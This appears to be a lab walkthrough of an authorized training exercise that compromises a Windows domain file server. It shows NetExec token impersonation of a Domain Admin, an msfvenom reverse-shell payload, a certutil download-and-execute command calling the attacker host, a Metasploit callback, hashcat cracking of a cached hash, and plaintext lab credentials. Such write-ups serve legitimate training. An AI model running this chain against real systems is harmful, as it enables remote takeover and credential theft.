# Live Continuation — Lessons 21–26 (Domain Admin Callback)

**Lab:** JHT HAL – NetExec (`netexec.lab`)  
**Date of live continuation:** 2026-12-31  
**Attacker:** Kali VPN `10.200.154.2`  
**Target:** FS01 `10.1.131.22`  
**Result:** ✅ **26/26 lessons complete** — impersonated `NETEXEC\johna` and received a Metasploit callback as a Domain Admin on FS01.

> All data is from the isolated, authorized JHT training lab. The payload `evidence/06-continuation/hal-shell.exe` is lab-only and points to `10.200.154.2:4444`; do not run it outside the lab.

## 1. What changed from the blocked run

On 2026-12-30, lesson 21 was blocked:

- `--loggedon-users` returned only `NETEXEC\FS01$`; `--qwinsta` showed no user.
- The BloodHound ZIP had zero sessions.
- FS01 LSA secrets did contain `johna`’s cached `DCC2` credential, and LDAP/BloodHound confirmed `johna` is in `Domain Admins`, so `johna` was recorded as the answer.

On 2026-12-31 the lab was started again. The VPN interface `tun0` was up, but FS01/DC01/SQL01 ports alternated between open and `filtered` for several minutes. Once the VMs finished booting, FS01 showed the live RDP session:

```text
$ nxc smb 10.1.131.22 -u "benjaminm" -p "w5gzI6&xx%aBqZC^GZ" --loggedon-users
SMB  10.1.131.22  445  FS01  [+] netexec.lab\benjaminm:w5gzI6&xx%aBqZC^GZ (Pwn3d!)
SMB  10.1.131.22  445  FS01  NETEXEC\johna                     logon_server: DC01
SMB  10.1.131.22  445  FS01  NETEXEC\FS01$                     logon_server:

$ nxc smb 10.1.131.22 -u "benjaminm" -p "w5gzI6&xx%aBqZC^GZ" --qwinsta
SESSIONNAME  USERNAME       ID  IPv4 Address     STATE         Desktop   ConnectTime
RDP-Tcp#0    NETEXEC\johna  2   10.1.91.233      Active        Unlocked  2026/12/31 04:59:40
```

Evidence: [`evidence/05-impersonation/live-johna-logon.txt`](evidence/05-impersonation/live-johna-logon.txt) (also captured at the end of [`evidence/06-continuation/network-check.txt`](evidence/06-continuation/network-check.txt)).

## 2. Important NetExec syntax note

The earlier draft used `--impersonate johna`. That is **not** a valid core SMB flag in this lab’s NetExec (`1.6.0 - 3L1N4`). The supported ways to run as the logged-on user are:

```bash
# Option A: list tokens, then impersonate a token ID
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -M impersonate
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' \
  -M impersonate -o 'TOKEN=7' 'EXEC=whoami'

# Option B: scheduled task as the logged-on user
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' \
  -M schtask_as -o 'USER=johna' 'CMD=whoami'
```

Token listing on the live FS01:

```text
Primary token ID: 0   High   NT AUTHORITY/SYSTEM
Primary token ID: 2   High   NETEXEC/benjaminm
Primary token ID: 7   High   NETEXEC/johna
Primary token ID: 10  Medium NETEXEC/johna
Primary token ID: 11  Medium NT AUTHORITY/SYSTEM
Primary token ID: 14  Low    NETEXEC/johna
```

Harmless proof with token 7:

```text
[*] Executing whoami as NETEXEC/johna
netexec\johna
[+] Impersonate binary successfully deleted
```

Evidence: [`evidence/06-continuation/impersonate-whoami.txt`](evidence/06-continuation/impersonate-whoami.txt).

## 3. Lessons 22–26 — exact live commands and results

### Lesson 22 — Reverse-shell payload

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=10.200.154.2 LPORT=4444 \
  -f exe -o /tmp/hal-shell.exe
```

Result: `Payload size: 460 bytes`, `Final size of exe file: 7680 bytes`, SHA-256 `d5fa3e095eedb94a065c17c95e0cafd597d27a95fc564f11ff8035ff433eca02`.

### Lesson 23 — Metasploit listener

Resource script used:

```text
use exploit/multi/handler
set payload windows/x64/shell_reverse_tcp
set LHOST 10.200.154.2
set LPORT 4444
set ExitOnSession false
exploit -j
sleep 55
sessions -l
sessions -i 1 -c "whoami & hostname & whoami /groups"
sleep 5
sessions -k 1
sleep 2
exit -y
```

```bash
msfconsole -q -r /tmp/hal-handler2.rc
```

Result: `Started reverse TCP handler on 10.200.154.2:4444`.

### Lesson 24 — Hosting and triggering the payload

```bash
python3 -m http.server 8080 --directory /tmp

nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' \
  -M impersonate -o 'TOKEN=7' \
  'EXEC=cmd.exe /c certutil -urlcache -split -f http://10.200.154.2:8080/hal-shell.exe C:\Windows\Temp\hal-shell.exe & C:\Windows\Temp\hal-shell.exe'
```

HTTP server log:

```text
10.1.131.22 - - [31/Dec/2026 10:47:03] "GET /hal-shell.exe HTTP/1.1" 200 -
10.1.131.22 - - [31/Dec/2026 10:47:04] "GET /hal-shell.exe HTTP/1.1" 200 -
```

The NetExec call timed out on the client side (`rc=124`) because the reverse shell stayed in the foreground; the download and callback both succeeded.

### Lesson 25 — Callback

```text
[*] Command shell session 1 opened (10.200.154.2:4444 -> 10.1.131.22:50012) at 2026-12-31 10:47:10 +0530

sessions -l
  1  shell x64/windows  Shell Banner: Microsoft Windows [Version 10.0.17763.5458]  10.200.154.2:4444 -> 10.1.131.22:50012

sessions -i 1 -c "whoami & hostname & whoami /groups"
netexec\johna
fs01
```

### Lesson 26 — You win

```text
NETEXEC\Domain Admins                          Group  S-1-5-21-...-512  Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                         Alias  S-1-5-32-544      Mandatory group, Enabled by default, Enabled group, Group owner
Mandatory Label\High Mandatory Level           Label  S-1-16-12288
```

The session was killed from Metasploit: `[*] Killing session 1`, `10.1.131.22 - Command shell session 1 closed.`

Full raw transcript: [`evidence/06-continuation/metasploit-callback.txt`](evidence/06-continuation/metasploit-callback.txt).

## 4. Cleanup status

- The payload was written to `C:\Windows\Temp\hal-shell.exe` on FS01.
- Metasploit killed session 1 successfully.
- Cleanup was issued with `-M impersonate -o TOKEN=7 'EXEC=cmd.exe /c del /f C:\Windows\Temp\hal-shell.exe'`, but FS01 became `filtered` again before the deletion output could be captured.
- Because the lab is disposable, **reset or tear down the lab VMs** to guarantee removal. See [`evidence/06-continuation/cleanup.txt`](evidence/06-continuation/cleanup.txt).

## 5. Fallback routes (not needed once the token was available)

### A. Crack the cached `johna` DCC2 hash offline

```bash
hashcat -m 2100 --potfile-disable \
  evidence/05-impersonation/johna-dcc2.hash \
  /usr/share/wordlists/rockyou.txt
```

Tried without a hit: 10k common passwords, first 200k `rockyou.txt`, first 1M `rockyou.txt`. A full `rockyou.txt` run at the benchmarked ~11,172 H/s would take roughly 21 minutes; it was not required because the live token appeared. If cracked, validate the password with `nxc smb 10.1.91.233 -u johna -p '<password>'` — `johna` is a Domain Admin.

### B. `schtask_as` instead of token impersonation

```bash
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' \
  -M schtask_as -o 'USER=johna' 'CMD=whoami'
```

The module can also upload/execute a binary with `BINARY=` and write output with `FILE=`/`LOCATION=`. Token impersonation was used because it was already proven with `whoami` and does not require creating a scheduled task.

### C. Trigger or wait for a Domain Admin logon

The intended lesson path requires an interactive admin session on FS01. If `--loggedon-users` shows only `FS01$`, either wait for the lab/member-server session to appear (as happened here) or use the cached DCC2 route above. Do not claim token impersonation without an actual token in the listing.

### D. ADCS / ESC review

Offline decode of the committed BloodHound ZIP:

- 33 certificate templates, 1 Enterprise CA (`NETEXEC-ADCS01-CA@NETEXEC.LAB`, `adcs01.netexec.lab`).
- 11 templates set `EnrolleeSuppliesSubject=true`: `EnrollmentAgentOffline`, `WebServer`, `CA`, `SubCA`, `IPSecIntermediateOffline`, `OfflineRouter`, `CEPEncryption`, `ExchangeUser`, `ExchangeUserSignature`, `CrossCA`, `CAExchange`.
- Only `OfflineRouter` has a client-auth EKU, and its `Enroll` ACEs are Domain Admins / Enterprise Admins only. None of the 11 grants low-privileged `Enroll` to Authenticated Users, Domain Users, or Domain Computers.
- Therefore no ESC1 pattern is present in the captured ACL data. Certipy was not run live; confirm with:

```bash
certipy-ad find -u 'johnh' -p 'plzsubscribe' -dc-ip 10.1.91.233 -vulnerable -stdout
```

Full offline output: [`evidence/06-continuation/adcs-offline-review.txt`](evidence/06-continuation/adcs-offline-review.txt). Note the installed binary is `certipy-ad`, not `certipy`.

## 6. Evidence and renders

| Artifact | Description |
|---|---|
| `evidence/05-impersonation/live-johna-logon.txt` | Live `--loggedon-users`, `--qwinsta`, `-M impersonate` token listing |
| `evidence/06-continuation/impersonate-whoami.txt` | Token 7 `whoami` = `netexec\johna` |
| `evidence/06-continuation/payload-generation.txt` | `msfvenom` output and SHA-256 |
| `evidence/06-continuation/hal-shell.exe` | Lab-only reverse-shell payload |
| `evidence/06-continuation/handler.rc` | Metasploit resource script |
| `evidence/06-continuation/metasploit-callback.txt` | Full callback session and group output |
| `evidence/06-continuation/http-server.log` | FS01 HTTP GET of the payload |
| `evidence/06-continuation/trigger-callback.txt` | Impersonated `certutil` download/execute output |
| `evidence/06-continuation/cleanup.txt` | Cleanup attempts and link-drop limitation |
| `evidence/06-continuation/adcs-offline-review.txt` | Offline ADCS template/ACL review |
| `assets/screenshots/06-johna-logon-and-impersonate-rendered.png` | Rendered proof of `johna` RDP logon and token impersonation |
| `assets/screenshots/07-callback-domain-admin-rendered.png` | Rendered proof of the callback as Domain Admin |
| `assets/screenshots/08-payload-http-trigger-rendered.png` | Rendered proof of payload generation, download, and trigger |

All rendered images are generated from the saved raw transcripts and are labelled as rendered, not native desktop screenshots.
